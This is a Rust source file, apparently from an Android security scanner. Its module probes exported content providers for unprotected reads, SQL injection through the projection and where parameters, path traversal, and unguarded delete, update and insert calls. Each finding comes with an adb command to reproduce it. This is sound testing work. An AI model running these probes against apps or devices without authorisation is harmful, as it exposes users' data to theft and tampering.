use crate::actions::{self, QuerySpec};
use crate::adb::Adb;
use crate::error::Result;
use crate::module::{Context, Module, Phase};
use crate::payloads::{
    PROVIDER_PATHS, SQLI_PROJECTION, SQLI_SELECTION, SQL_ERROR_MARKERS, TRAVERSAL_PAYLOADS,
};
use crate::report::{Finding, Report, Severity};
use crate::surface::{Component, ComponentKind};

use super::common;

#[derive(Debug)]
pub struct ProviderModule;

impl Module for ProviderModule {
    fn name(&self) -> &'static str {
        "providers"
    }

    fn phase(&self) -> Phase {
        Phase::Attack
    }

    fn about(&self) -> &'static str {
        "dump exported providers and probe for sql injection, path traversal and unguarded writes"
    }

    fn run(&self, ctx: &Context<'_>) -> Result<Report> {
        let surface = ctx.surface()?;
        let mut report = Report::new(self.name());

        let wanted = &ctx.options.authorities;
        let targets: Vec<&Component> = surface
            .of_kind(ComponentKind::Provider)
            .filter(|c| c.exported && c.reachable)
            .filter(|c| {
                wanted.is_empty() || c.authorities.iter().any(|a| wanted.iter().any(|w| w == a))
            })
            .collect();

        if targets.is_empty() {
            report.note("no reachable exported provider in the current surface");
            return Ok(report);
        }

        for provider in targets {
            for authority in &provider.authorities {
                if !wanted.is_empty() && !wanted.iter().any(|w| w == authority) {
                    continue;
                }
                attack_authority(
                    ctx.adb,
                    authority,
                    provider,
                    &surface.package,
                    ctx,
                    &mut report,
                );
            }
        }

        report.sort();
        Ok(report)
    }
}

fn attack_authority(
    adb: &Adb,
    authority: &str,
    provider: &Component,
    package: &str,
    ctx: &Context<'_>,
    report: &mut Report,
) {
    let component = provider.qualified_name(package);
    let base = format!("content://{authority}");

    let readable_paths = mass_query(adb, &base, &component, ctx, report);
    let probe_uri = readable_paths
        .first()
        .cloned()
        .unwrap_or_else(|| format!("{base}/notes"));

    sql_injection(adb, &probe_uri, &component, ctx, report);
    path_traversal(adb, &base, &component, ctx, report);
    write_probes(adb, &probe_uri, &component, ctx, report);
}

struct PathProbe {
    readable_uri: Option<String>,
    finding: Option<Finding>,
}

fn mass_query(
    adb: &Adb,
    base: &str,
    component: &str,
    ctx: &Context<'_>,
    report: &mut Report,
) -> Vec<String> {
    let base = base.to_string();
    let component = component.to_string();
    let probes = crate::module::map_parallel(
        PROVIDER_PATHS.to_vec(),
        ctx.limits.workers(),
        ctx.rate(),
        |path| probe_path(adb, &base, &component, path),
    );

    report.attempts += probes.len() as u64;
    let mut readable = Vec::new();
    for probe in probes {
        if let Some(uri) = probe.readable_uri {
            readable.push(uri);
        }
        if let Some(finding) = probe.finding {
            report.push(finding);
        }
    }
    readable
}

fn probe_path(adb: &Adb, base: &str, component: &str, path: &str) -> PathProbe {
    let uri = if path.is_empty() {
        base.to_string()
    } else {
        format!("{base}/{path}")
    };
    let empty = PathProbe {
        readable_uri: None,
        finding: None,
    };
    let Ok(output) = actions::content_query(
        adb,
        &QuerySpec {
            uri: &uri,
            projection: None,
            selection: None,
            sort: None,
        },
    ) else {
        return empty;
    };
    let text = actions::combined(&output);
    if actions::looks_rejected(&text) || text.contains("No result found") || text.is_empty() {
        return empty;
    }
    if actions::parse_rows(&text).is_empty() && !text.contains("Row:") {
        return empty;
    }

    let canaries = common::canary_tokens(&text);
    let secrets = common::secret_hits(&text);
    let finding = if canaries.is_empty() && secrets.is_empty() {
        Finding::new(
            "providers",
            Severity::Medium,
            "provider path is queryable without permission",
        )
        .component(component)
        .vector("content query")
        .evidence(format!("uri {uri}\n{}", truncate(&text, 900)))
        .reproduce(format!("adb shell content query --uri {uri}"))
    } else {
        Finding::new(
            "providers",
            Severity::High,
            "provider returns sensitive data to any caller",
        )
        .component(component)
        .vector("content query")
        .evidence(format!(
            "uri {uri}\nmarkers: {}\n{}",
            join_markers(&canaries, &secrets),
            truncate(&text, 1500)
        ))
        .reproduce(format!("adb shell content query --uri {uri}"))
    };

    PathProbe {
        readable_uri: Some(uri),
        finding: Some(finding),
    }
}

fn sql_injection(adb: &Adb, uri: &str, component: &str, ctx: &Context<'_>, report: &mut Report) {
    for payload in SQLI_PROJECTION {
        ctx.throttle();
        let Ok(output) = actions::content_query(
            adb,
            &QuerySpec {
                uri,
                projection: Some(payload),
                selection: None,
                sort: None,
            },
        ) else {
            continue;
        };
        report.attempts += 1;
        let text = actions::combined(&output);
        if injection_confirmed(&text) {
            report.push(
                Finding::new(
                    "providers",
                    Severity::High,
                    "SQL injection through the projection parameter",
                )
                .component(component)
                .vector("content query --projection")
                .evidence(format!("projection `{payload}`\n{}", truncate(&text, 1500)))
                .reproduce(format!(
                    "adb shell content query --uri {uri} --projection \"{payload}\""
                )),
            );
            break;
        }
    }

    for payload in SQLI_SELECTION {
        ctx.throttle();
        let Ok(output) = actions::content_query(
            adb,
            &QuerySpec {
                uri,
                projection: None,
                selection: Some(payload),
                sort: None,
            },
        ) else {
            continue;
        };
        report.attempts += 1;
        let text = actions::combined(&output);
        if injection_confirmed(&text) {
            report.push(
                Finding::new(
                    "providers",
                    Severity::High,
                    "SQL injection through the selection parameter",
                )
                .component(component)
                .vector("content query --where")
                .evidence(format!("selection `{payload}`\n{}", truncate(&text, 1500)))
                .reproduce(format!(
                    "adb shell content query --uri {uri} --where \"{payload}\""
                )),
            );
            break;
        }
    }

    let t = count_rows(adb, uri, Some("1=1"), ctx);
    let f = count_rows(adb, uri, Some("1=1 AND 1=2"), ctx);
    report.attempts += 2;
    if let (Some(t), Some(f)) = (t, f) {
        if t > 0 && f == 0 {
            report.push(
                Finding::new(
                    "providers",
                    Severity::Low,
                    "selection parameter reaches the query planner unsanitised",
                )
                .component(component)
                .vector("content query --where")
                .evidence(format!(
                    "`1=1` returned {t} row(s), `1=1 AND 1=2` returned {f}; the caller controls the WHERE clause"
                ))
                .reproduce(format!(
                    "adb shell content query --uri {uri} --where \"1=1 AND 1=2\""
                )),
            );
        }
    }
}

fn path_traversal(adb: &Adb, base: &str, component: &str, ctx: &Context<'_>, report: &mut Report) {
    for payload in TRAVERSAL_PAYLOADS {
        let uri = format!("{base}/{payload}");
        ctx.throttle();
        let Ok(output) = actions::content_read(adb, &uri) else {
            continue;
        };
        report.attempts += 1;
        let text = actions::combined(&output);
        if text.is_empty()
            || text.contains("FileNotFoundException")
            || actions::looks_rejected(&text)
        {
            continue;
        }
        let canaries = common::canary_tokens(&text);
        let looks_like_file = text.contains("SQLite format 3")
            || text.starts_with("<?xml")
            || text.contains("<map>")
            || !canaries.is_empty();
        if looks_like_file {
            report.push(
                Finding::new(
                    "providers",
                    Severity::High,
                    "path traversal in an exported file provider",
                )
                .component(component)
                .vector("content read")
                .evidence(format!(
                    "uri {uri}\nmarkers: {}\n{}",
                    if canaries.is_empty() {
                        "file signature".to_string()
                    } else {
                        canaries.join(", ")
                    },
                    truncate(&text, 1200)
                ))
                .reproduce(format!("adb shell content read --uri {uri}")),
            );
            break;
        }
    }
}

fn write_probes(adb: &Adb, uri: &str, component: &str, ctx: &Context<'_>, report: &mut Report) {
    ctx.throttle();
    if let Ok(output) = actions::content_write(adb, "delete", uri, &[], Some("1=0")) {
        report.attempts += 1;
        let text = actions::combined(&output);
        if !actions::looks_rejected(&text) {
            report.push(
                Finding::new(
                    "providers",
                    Severity::High,
                    "exported provider accepts delete without a permission",
                )
                .component(component)
                .vector("content delete")
                .evidence(format!(
                    "delete with `WHERE 1=0` was accepted (no SecurityException)\n{}",
                    truncate(&text, 400)
                ))
                .reproduce(format!(
                    "adb shell content delete --uri {uri} --where \"1=0\""
                )),
            );
        }
    }

    ctx.throttle();
    if let Ok(output) = actions::content_write(
        adb,
        "update",
        uri,
        &[("prowl_probe".to_string(), "prowl".to_string())],
        Some("1=0"),
    ) {
        report.attempts += 1;
        let text = actions::combined(&output);
        if !actions::looks_rejected(&text) && !text.contains("no such column: prowl_probe") {
            report.push(
                Finding::new(
                    "providers",
                    Severity::High,
                    "exported provider accepts update without a permission",
                )
                .component(component)
                .vector("content update")
                .evidence(format!(
                    "update with `WHERE 1=0` passed the permission gate\n{}",
                    truncate(&text, 400)
                ))
                .reproduce(format!(
                    "adb shell content update --uri {uri} --bind prowl_probe:s:prowl --where \"1=0\""
                )),
            );
        } else if text.contains("no such column: prowl_probe") {
            report.push(
                Finding::new(
                    "providers",
                    Severity::High,
                    "exported provider reached update() without a permission",
                )
                .component(component)
                .vector("content update")
                .evidence(
                    "the column error proves update() executed for an unprivileged caller"
                        .to_string(),
                )
                .reproduce(format!(
                    "adb shell content update --uri {uri} --bind col:s:v --where \"1=0\""
                )),
            );
        }
    }

    if ctx.options.aggressive {
        ctx.throttle();
        let marker = "PROWL_WRITE_PROBE";
        if let Ok(output) = actions::content_write(
            adb,
            "insert",
            uri,
            &[("title".to_string(), marker.to_string())],
            None,
        ) {
            report.attempts += 1;
            let text = actions::combined(&output);
            if !actions::looks_rejected(&text) {
                report.push(
                    Finding::new(
                        "providers",
                        Severity::Critical,
                        "exported provider is writable, a row was inserted",
                    )
                    .component(component)
                    .vector("content insert")
                    .evidence(format!(
                        "inserted a row with title `{marker}` as an unprivileged caller\n{}",
                        truncate(&text, 400)
                    ))
                    .reproduce(format!(
                        "adb shell content insert --uri {uri} --bind title:s:{marker}"
                    )),
                );
            }
        }
    } else {
        report.note("insert probing skipped; pass --aggressive to write a tagged row");
    }
}

fn count_rows(adb: &Adb, uri: &str, selection: Option<&str>, ctx: &Context<'_>) -> Option<usize> {
    ctx.throttle();
    let output = actions::content_query(
        adb,
        &QuerySpec {
            uri,
            projection: None,
            selection,
            sort: None,
        },
    )
    .ok()?;
    let text = actions::combined(&output);
    if actions::looks_rejected(&text) {
        return None;
    }
    Some(
        text.lines()
            .filter(|l| l.trim_start().starts_with("Row:"))
            .count(),
    )
}

fn injection_confirmed(text: &str) -> bool {
    text.contains("CREATE TABLE")
        || text.contains("sqlite_master")
        || SQL_ERROR_MARKERS.iter().any(|m| text.contains(m))
}

fn join_markers(canaries: &[String], secrets: &[String]) -> String {
    let mut all = canaries.to_vec();
    all.extend(secrets.iter().cloned());
    all.join(", ")
}

fn truncate(text: &str, limit: usize) -> String {
    let trimmed = text.trim();
    if trimmed.chars().count() <= limit {
        return trimmed.to_string();
    }
    let cut: String = trimmed.chars().take(limit).collect();
    format!("{cut}\n... [truncated]")
}
